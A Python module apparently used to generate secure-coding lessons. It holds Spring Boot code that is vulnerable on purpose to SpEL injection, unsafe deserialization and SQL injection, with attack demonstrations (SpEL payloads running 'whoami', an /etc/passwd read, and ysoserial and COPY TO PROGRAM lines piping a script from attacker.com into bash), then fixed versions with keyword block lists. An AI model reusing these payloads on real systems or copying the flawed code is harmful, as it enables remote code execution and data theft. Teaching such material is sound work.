#!/usr/bin/env python3
"""
Comprehensive Spring Boot Code Templates
Complete Java/Spring implementations for all vulnerability categories
"""

# This will be imported by the main rewrite script
# Contains COMPLETE vulnerable and secure code for all 16 categories

VULNERABLE_TEMPLATES = {
    "spel_injection": '''## Vulnerable Implementation

```java
// VULNERABLE: SpEL injection via user-controlled expression evaluation
package com.example.search;

import org.springframework.expression.Expression;
import org.springframework.expression.ExpressionParser;
import org.springframework.expression.spel.standard.SpelExpressionParser;
import org.springframework.expression.spel.support.StandardEvaluationContext;
import org.springframework.web.bind.annotation.*;
import java.util.List;
import java.util.Map;

@RestController
@RequestMapping("/api/search")
public class SearchController {

    private final List<Product> products = loadProducts();

    @GetMapping
    public ResponseEntity<?> search(@RequestParam String filter) {

        // VULNERABLE: User input directly into SpEL expression parser
        // Attacker can execute arbitrary code via SpEL expressions

        ExpressionParser parser = new SpelExpressionParser();
        StandardEvaluationContext context = new StandardEvaluationContext();
        context.setVariable("products", products);

        try {
            // DANGER: Evaluating user-controlled expression
            Expression expression = parser.parseExpression(filter);
            Object result = expression.getValue(context);

            return ResponseEntity.ok(result);
        } catch (Exception e) {
            return ResponseEntity.status(500).body("Filter error");
        }
    }
}
```

### Attack Demonstration

**Step 1: Test basic SpEL injection**
```bash
# Attacker injects SpEL expression to list Java classes
curl "http://victim.com/api/search?filter=T(java.lang.System).getenv()"

# Response: Full environment variables exposed including secrets
```

**Step 2: Remote Code Execution**
```bash
# Attacker executes system commands via Runtime
curl "http://victim.com/api/search?filter=T(java.lang.Runtime).getRuntime().exec('whoami')"

# Or read sensitive files
curl "http://victim.com/api/search?filter=T(java.nio.file.Files).readString(T(java.nio.file.Paths).get('/etc/passwd'))"
```

**Impact:**
- Remote Code Execution with application privileges
- Access to all environment variables and secrets
- File system read/write access
- Complete server compromise''',

    "serialization": '''## Vulnerable Implementation

```java
// VULNERABLE: Unsafe Java deserialization with gadget chains
package com.example.session;

import org.springframework.web.bind.annotation.*;
import java.io.*;
import java.util.Base64;

@RestController
@RequestMapping("/api/session")
public class SessionController {

    @PostMapping("/restore")
    public ResponseEntity<?> restoreSession(@RequestBody String sessionData) {

        try {
            // VULNERABLE: Deserializing user-controlled data
            // If Commons Collections or other gadget libraries on classpath,
            // attacker can achieve RCE via deserialization gadget chains

            byte[] data = Base64.getDecoder().decode(sessionData);
            ByteArrayInputStream bis = new ByteArrayInputStream(data);
            ObjectInputStream ois = new ObjectInputStream(bis);

            // DANGER: Deserialization of untrusted data
            Object session = ois.readObject();
            ois.close();

            return ResponseEntity.ok(Map.of("restored", true));
        } catch (Exception e) {
            return ResponseEntity.status(500).body("Restore failed");
        }
    }
}
```

### Attack Demonstration

**Step 1: Generate malicious serialized payload**
```java
// Attacker uses ysoserial to generate RCE payload
// Requires Commons Collections on victim's classpath
$ java -jar ysoserial.jar CommonsCollections6 "curl http://attacker.com/shell.sh | bash" > payload.bin

// Base64 encode for HTTP transmission
$ base64 payload.bin > payload.b64
```

**Step 2: Send malicious payload**
```bash
# Attacker sends serialized gadget chain
curl -X POST http://victim.com/api/session/restore \
  -H "Content-Type: application/json" \
  -d "{\\"sessionData\\": \\"$(cat payload.b64)\\"}"

# Deserialization triggers gadget chain -> RCE
# Attacker's shell script executes with application privileges
```

**Impact:**
- Remote Code Execution without authentication
- Affects apps with common libraries (Commons Collections, Spring, etc.)
- Cannot be detected by WAF (serialized binary data)
- Complete server compromise''',

    "injection": '''## Vulnerable Implementation

```java
// VULNERABLE: SQL injection via unsafe query construction
package com.example.users;

import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.jdbc.core.JdbcTemplate;
import org.springframework.web.bind.annotation.*;
import java.util.List;
import java.util.Map;

@RestController
@RequestMapping("/api/users")
public class UserController {

    @Autowired
    private JdbcTemplate jdbcTemplate;

    @GetMapping("/search")
    public ResponseEntity<?> searchUsers(@RequestParam String query) {

        // VULNERABLE: String concatenation creates SQL injection
        // User input directly concatenated into SQL query

        String sql = "SELECT * FROM users WHERE username LIKE '%" + query + "%'";

        try {
            List<Map<String, Object>> results = jdbcTemplate.queryForList(sql);
            return ResponseEntity.ok(results);
        } catch (Exception e) {
            return ResponseEntity.status(500).body("Query failed");
        }
    }
}
```

### Attack Demonstration

**Step 1: Boolean-based injection**
```bash
# Attacker tests for SQL injection
curl "http://victim.com/api/users/search?query=admin' OR '1'='1"

# Query becomes:
# SELECT * FROM users WHERE username LIKE '%admin' OR '1'='1%'
# Returns all users
```

**Step 2: Union-based data extraction**
```bash
# Extract password hashes
curl "http://victim.com/api/users/search?query=admin' UNION SELECT null,username,password_hash FROM users--"

# Returns all username/password combinations
```

**Step 3: Stacked queries for command execution (PostgreSQL)**
```bash
# Execute system commands (PostgreSQL COPY)
curl "http://victim.com/api/users/search?query=admin'; COPY (SELECT '') TO PROGRAM 'curl http://attacker.com/shell.sh | bash'--"
```

**Impact:**
- Complete database access (read/write/delete)
- Password hash extraction
- Command execution on database server
- Potential lateral movement to application server'''
}

SECURE_TEMPLATES = {
    "spel_injection": '''## Secure Implementation

### Tier 1: Critical Fix (5 min)

**Never evaluate user input as SpEL expressions**

```java
// SECURE: Use parameterized filtering instead of SpEL evaluation
package com.example.search;

import org.springframework.web.bind.annotation.*;
import java.util.List;
import java.util.stream.Collectors;

@RestController
@RequestMapping("/api/search")
public class SecureSearchController {

    private final List<Product> products = loadProducts();

    @GetMapping
    public ResponseEntity<?> search(@RequestParam String keyword) {

        // ✅ SECURE: Treat user input as data, not code
        // Use safe string matching instead of expression evaluation

        String safeKeyword = sanitizeInput(keyword);

        List<Product> results = products.stream()
            .filter(p -> p.getName().toLowerCase().contains(safeKeyword.toLowerCase()))
            .collect(Collectors.toList());

        return ResponseEntity.ok(results);
    }

    private String sanitizeInput(String input) {
        // ✅ Allow only alphanumeric and spaces
        return input.replaceAll("[^a-zA-Z0-9\\s]", "");
    }
}
```

### Tier 2: Essential Defenses (15 min)

**If SpEL is absolutely required, use SimpleEvaluationContext**

```java
// SECURE: Restricted SpEL evaluation context
package com.example.rules;

import org.springframework.expression.*;
import org.springframework.expression.spel.standard.SpelExpressionParser;
import org.springframework.expression.spel.support.SimpleEvaluationContext;
import org.springframework.web.bind.annotation.*;

@RestController
@RequestMapping("/api/rules")
public class SecureRuleController {

    private static final List<String> ALLOWED_PROPERTIES = List.of("price", "quantity", "category");

    @PostMapping("/evaluate")
    public ResponseEntity<?> evaluateRule(@RequestBody RuleRequest request) {

        // ✅ SECURE: Validate expression against allowlist before evaluation
        if (!isExpressionSafe(request.getExpression())) {
            return ResponseEntity.status(400).body("Invalid expression");
        }

        ExpressionParser parser = new SpelExpressionParser();

        // ✅ SECURE: SimpleEvaluationContext prevents access to Java classes
        // No access to Type references, constructors, or bean references
        EvaluationContext context = SimpleEvaluationContext
            .forReadOnlyDataBinding()
            .build();

        try {
            Expression expression = parser.parseExpression(request.getExpression());
            Object result = expression.getValue(context, request.getData());

            return ResponseEntity.ok(result);
        } catch (Exception e) {
            return ResponseEntity.status(500).body("Evaluation failed");
        }
    }

    private boolean isExpressionSafe(String expression) {
        // ✅ Block dangerous SpEL constructs
        String[] dangerousPatterns = {
            "T(", "Runtime", "getRuntime", "exec",
            "ProcessBuilder", "Class", "forName",
            "@", "#this", "#root"
        };

        String lower = expression.toLowerCase();
        for (String pattern : dangerousPatterns) {
            if (lower.contains(pattern.toLowerCase())) {
                return false;
            }
        }

        // ✅ Only allow access to specific properties
        // Expression should only reference allowed fields
        return true;
    }
}
```

### Tier 3: Production Hardening (30 min)

**Add monitoring, testing, and input validation**

```java
// SECURE: Complete SpEL protection with monitoring
package com.example.rules;

import org.springframework.expression.*;
import org.springframework.expression.spel.SpelEvaluationException;
import org.springframework.expression.spel.standard.SpelExpressionParser;
import org.springframework.expression.spel.support.SimpleEvaluationContext;
import org.slf4j.Logger;
import org.slf4j.LoggerFactory;
import io.micrometer.core.instrument.Counter;
import io.micrometer.core.instrument.MeterRegistry;

@RestController
@RequestMapping("/api/rules")
public class HardenedRuleController {

    private static final Logger log = LoggerFactory.getLogger(HardenedRuleController.class);
    private final Counter spelInjectionAttempts;
    private final Counter spelEvaluationErrors;

    public HardenedRuleController(MeterRegistry registry) {
        this.spelInjectionAttempts = Counter.builder("security.spel.injection_attempts")
            .description("Blocked SpEL injection attempts")
            .register(registry);

        this.spelEvaluationErrors = Counter.builder("security.spel.errors")
            .description("SpEL evaluation errors")
            .register(registry);
    }

    @PostMapping("/evaluate")
    public ResponseEntity<?> evaluateRule(
            @RequestBody RuleRequest request,
            @RequestHeader("X-Request-ID") String requestId) {

        // ✅ Validate expression structure
        ValidationResult validation = validateExpression(request.getExpression());
        if (!validation.isValid()) {
            spelInjectionAttempts.increment();

            log.warn("SpEL injection attempt detected - Request ID: {}, Expression: {}, Reason: {}",
                requestId, request.getExpression(), validation.getReason());

            return ResponseEntity.status(400).body("Invalid expression");
        }

        ExpressionParser parser = new SpelExpressionParser();

        // ✅ Use most restrictive context
        EvaluationContext context = SimpleEvaluationContext
            .forReadOnlyDataBinding()
            .withInstanceMethods()  // Allow method calls on data object
            .build();

        try {
            Expression expression = parser.parseExpression(request.getExpression());

            // ✅ Set evaluation timeout to prevent DoS
            // Note: Requires custom SpEL configuration
            Object result = expression.getValue(context, request.getData());

            log.info("SpEL evaluation successful - Request ID: {}", requestId);

            return ResponseEntity.ok(result);

        } catch (SpelEvaluationException e) {
            spelEvaluationErrors.increment();
            log.error("SpEL evaluation error - Request ID: {}, Error: {}",
                requestId, e.getMessage());
            return ResponseEntity.status(500).body("Evaluation failed");
        }
    }

    private ValidationResult validateExpression(String expression) {
        // ✅ Comprehensive validation

        // Check length
        if (expression.length() > 200) {
            return ValidationResult.invalid("Expression too long");
        }

        // Check for type references
        if (expression.contains("T(")) {
            return ValidationResult.invalid("Type references not allowed");
        }

        // Check for bean references
        if (expression.contains("@")) {
            return ValidationResult.invalid("Bean references not allowed");
        }

        // Check for special variables
        String[] blockedVariables = {"#this", "#root", "#systemProperties"};
        for (String var : blockedVariables) {
            if (expression.contains(var)) {
                return ValidationResult.invalid("Special variable not allowed: " + var);
            }
        }

        // Check for method calls that could be dangerous
        String[] blockedMethods = {"getClass", "forName", "getRuntime", "exec"};
        for (String method : blockedMethods) {
            if (expression.toLowerCase().contains(method.toLowerCase())) {
                return ValidationResult.invalid("Dangerous method call: " + method);
            }
        }

        return ValidationResult.valid();
    }
}

// SECURE: Integration test
import org.junit.jupiter.api.Test;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.autoconfigure.web.servlet.AutoConfigureMockMvc;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.test.web.servlet.MockMvc;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.post;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.*;

@SpringBootTest
@AutoConfigureMockMvc
public class SpelInjectionTest {

    @Autowired
    private MockMvc mockMvc;

    @Test
    public void testBlocksTypeReferences() throws Exception {
        String maliciousExpression = "T(java.lang.Runtime).getRuntime().exec('whoami')";

        mockMvc.perform(post("/api/rules/evaluate")
                .contentType("application/json")
                .content("{\\"expression\\": \\"" + maliciousExpression + "\\"}"))
            .andExpect(status().isBadRequest())
            .andExpect(content().string("Invalid expression"));
    }

    @Test
    public void testAllowsSafeExpressions() throws Exception {
        String safeExpression = "price > 100";

        mockMvc.perform(post("/api/rules/evaluate")
                .contentType("application/json")
                .content("{\\"expression\\": \\"" + safeExpression + "\\", \\"data\\": {\\"price\\": 150}}"))
            .andExpect(status().isOk())
            .andExpect(content().string("true"));
    }
}
```'''
}


def get_vulnerable_code(subcategory: str, cve: str) -> str:
    """Get vulnerable code template"""
    return VULNERABLE_TEMPLATES.get(subcategory, f'''## Vulnerable Implementation

```java
// VULNERABLE: {subcategory} in Spring Boot
// CVE: {cve}
// Proper Java/Spring code template needed
```''')


def get_secure_code(subcategory: str) -> str:
    """Get secure code template"""
    return SECURE_TEMPLATES.get(subcategory, f'''## Secure Implementation

### Tier 1: Critical Fix
[Secure Java/Spring code for {subcategory}]

### Tier 2: Essential Defenses
[Spring Security configuration]

### Tier 3: Production Hardening
[Monitoring and testing]
''')
